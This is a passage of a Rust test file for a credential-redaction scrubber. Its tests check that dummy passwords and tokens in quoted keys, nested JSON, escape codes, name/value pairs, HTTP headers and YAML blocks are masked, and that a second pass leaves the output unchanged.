            format!(r#"cfg "password:"{M}""#),
        ),
        (
            r#"msg="enter password:" hunter2"#,
            format!(r#"msg="enter password:"{M}""#),
        ),
    ] {
        assert_eq!(out(text), want, "{text}");
    }
}

/// A value that closes a quoted key, as in `"pass=word"=x`, is part of a
/// credential's name, so the value after that key masks as well.
#[test]
fn a_value_closing_a_quoted_key_masks_the_value_after_it() {
    const M: &str = "[CREDENTIAL_FIELD_REDACTED]";
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    for (text, want) in [
        (r#""pass=word"=hunter2"#, format!(r#""pass={M}"={M}"#)),
        (
            r#""pass:word"=hunter2 u=b"#,
            format!(r#""pass:{M}"={M} u=b"#),
        ),
        (r#""pass=word": hunter2"#, format!(r#""pass={M}": {M}"#)),
        (
            r#""pass=word"="hunter2", b=1"#,
            format!(r#""pass={M}"="{M}", b=1"#),
        ),
        ("'pass=word'=hunter2", format!("'pass={M}'={M}")),
        (r#""password=1"=hunter2"#, format!(r#""password=1"={M}"#)),
        (
            r#""db.pass=word" = hunter2"#,
            format!(r#""db.pass={M}" = {M}"#),
        ),
        (
            r#"{"pass=word":"hunter2","n":1}"#,
            format!(r#"{{"pass={M}":"{M}","n":1}}"#),
        ),
        (
            r#"{"m":"\"pass=word\"=hunter2"}"#,
            format!(r#"{{"m":"\"pass={M}\"={M}"}}"#),
        ),
        (
            r#"msg="password=word" user=bob"#,
            format!(r#"msg="password={M}" user=bob"#),
        ),
    ] {
        let out = s.scrub_text(text.as_bytes()).unwrap();
        assert_eq!(String::from_utf8(out).unwrap(), want, "{text}");
        assert_eq!(s.scrub_text(want.as_bytes()), None, "{want} again");
    }
}

/// `repr` of JSON that holds JSON doubles the backslash of each quote inside,
/// so where a value closes is unclear and it masks to the end of its line.
#[test]
fn a_quote_after_doubled_backslashes_masks_to_the_end_of_the_line() {
    const M: &str = "[CREDENTIAL_FIELD_REDACTED]";
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let repr = |inner: serde_json::Value| {
        let held = serde_json::json!({"a": inner.to_string(), "keep": "visible"}).to_string();
        format!("'{}'", held.replace('\\', "\\\\").replace('\'', "\\'"))
    };
    for inner in [
        serde_json::json!({"password": "hunter2 x"}),
        serde_json::json!({"password": "hunter2\\"}),
        serde_json::json!({"msg": "Enter password:", "token": "&hunter2"}),
        serde_json::json!({"cmd": "PASSWORD=\"part1\"'hunter2'"}),
        serde_json::json!({"cmd": "password=\"a\"\\hunter2"}),
        serde_json::json!({"cmd": serde_json::json!({"cmd": "password: \"a\";hunter2"}).to_string()}),
        serde_json::json!({"cmd": "run --password \"hunter2 x\""}),
    ] {
        let text = format!("{}\nnext line", repr(inner));
        let out = String::from_utf8(s.scrub_text(text.as_bytes()).unwrap()).unwrap();
        assert!(!out.contains("hunter2") && out.contains(M), "{text}: {out}");
        assert!(out.ends_with("\nnext line"), "{text}: {out}");
        assert_eq!(s.scrub_text(out.as_bytes()), None, "{out} again");
    }
}

/// Of a run of `\` before `u001b[`, the last opens a code only when the run is
/// odd. An even run is escaped backslashes, so `\\u001b[0m` closing a value is
/// text of the value and masks with it.
#[test]
fn an_escaped_backslash_before_u001b_opens_no_code() {
    for (text, want) in [
        (
            r#"{"msg":"bearer hunter2\\u001b[0m"}"#,
            format!(r#"{{"msg":"bearer {MASK}"}}"#),
        ),
        (
            r#"{"msg":"bearer hunter2\\u001B[0m next"}"#,
            format!(r#"{{"msg":"bearer {MASK} next"}}"#),
        ),
        (
            r#"{"msg":"bearer hunter2\u001b[0m"}"#,
            format!(r#"{{"msg":"bearer {MASK}\u001b[0m"}}"#),
        ),
        (
            r#"{"msg":"bearer hunter2\\\u001b[0m"}"#,
            format!(r#"{{"msg":"bearer {MASK}\u001b[0m"}}"#),
        ),
    ] {
        assert_eq!(masked(text), want, "{text:?}");
        assert_eq!(masked(&want), want, "a second pass: {text:?}");
    }
}

/// A `name=` and a `value=` next to each other pair once, either way round, so
/// a value its name already took is never read with the name after it.
#[test]
fn a_value_already_paired_keeps_its_own_name() {
    for (text, want) in [
        (
            r#"name="user"; value="alice"; name="password"; value="hunter2""#,
            format!(r#"name="user"; value="alice"; name="password"; value="{MASK}""#),
        ),
        (
            "name=user value=alice name=password value=hunter2",
            format!("name=user value=alice name=password value={MASK}"),
        ),
        (
            r#"value="alice"; name="user"; value="hunter2"; name="password""#,
            format!(r#"value="alice"; name="user"; value="{MASK}"; name="password""#),
        ),
        (
            r#"name="password"; value="hunter2""#,
            format!(r#"name="password"; value="{MASK}""#),
        ),
        (
            r#"value="hunter2"; name="password""#,
            format!(r#"value="{MASK}"; name="password""#),
        ),
    ] {
        assert_eq!(masked(text), want, "{text:?}");
        assert_eq!(masked(&want), want, "a second pass: {text:?}");
    }
}

/// A value after a credential's `name=` masks, whatever the pairs before it
/// did: a pair keeps an earlier value from masking twice, never a later one.
#[test]
fn a_value_after_a_credential_name_masks_whatever_paired_before() {
    for (text, want) in [
        (
            r#"value="x"; name="password"; value="y""#,
            format!(r#"value="{MASK}"; name="password"; value="{MASK}""#),
        ),
        (
            "value=x name=password value=y",
            format!("value={MASK} name=password value={MASK}"),
        ),
        (
            r#"value="x"; name="user"; value="y""#,
            r#"value="x"; name="user"; value="y""#.to_owned(),
        ),
    ] {
        assert_eq!(masked(text), want, "{text:?}");
        assert_eq!(masked(&want), want, "a second pass: {text:?}");
    }
}

/// A credential key with no value takes none from a next line that opens with another credential's
/// whole name. Any other next line is its value.
#[test]
fn a_credential_on_the_line_after_an_empty_one_masks() {
    let mut wrong = Vec::new();
    for (text, want) in [
        (
            "X-Api-Key:\r\nAuthorization: Basic hunter2xyz\r\nAccept: */*",
            "X-Api-Key:\r\nAuthorization: [M]\r\nAccept: */*",
        ),
        (
            "X-Api-Key: \r\nCookie: a=hunter2; b=p4ss\r\nHost: db1",
            "X-Api-Key: \r\nCookie: [M]\r\nHost: db1",
        ),
        (
            "Proxy-Authorization:\nAuthorization: Basic hunter2xyz\n",
            "Proxy-Authorization:\nAuthorization: [M]\n",
        ),
        (
            "db_password:\n\n  api_key=hunter2",
            "db_password:\n\n  api_key=[M]",
        ),
        (
            "password:\ntoken:\ndbSecret: p4ss",
            "password:\ntoken:\ndbSecret: [M]",
        ),
        (
            "password:\n  hunter2\nuser: bob",
            "password:\n  [M]\nuser: bob",
        ),
        ("password:\n  a1&password = p4ss", "password:\n  [M] = p4ss"),
        ("password:\n  hunterpassword=x y", "password:\n  [M] y"),
        ("password:\n  hunter2Token=x y", "password:\n  [M] y"),
        ("password:\n  a2-api-key: x", "password:\n  [M] x"),
        (
            "password:\n  \"token: a1 p4ss\"\nx",
            "password:\n  \"[M]\"\nx",
        ),
        (
            "password: |\n  token: a1 b2\n  p4ss\nuser: bob",
            "password: [M]\nuser: bob",
        ),
    ] {
        let out = masked(text).replace(MASK, "[M]");
        if out != want || masked(&want.replace("[M]", MASK)).replace(MASK, "[M]") != want {
            wrong.push(format!("{text:?} {out:?}"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}
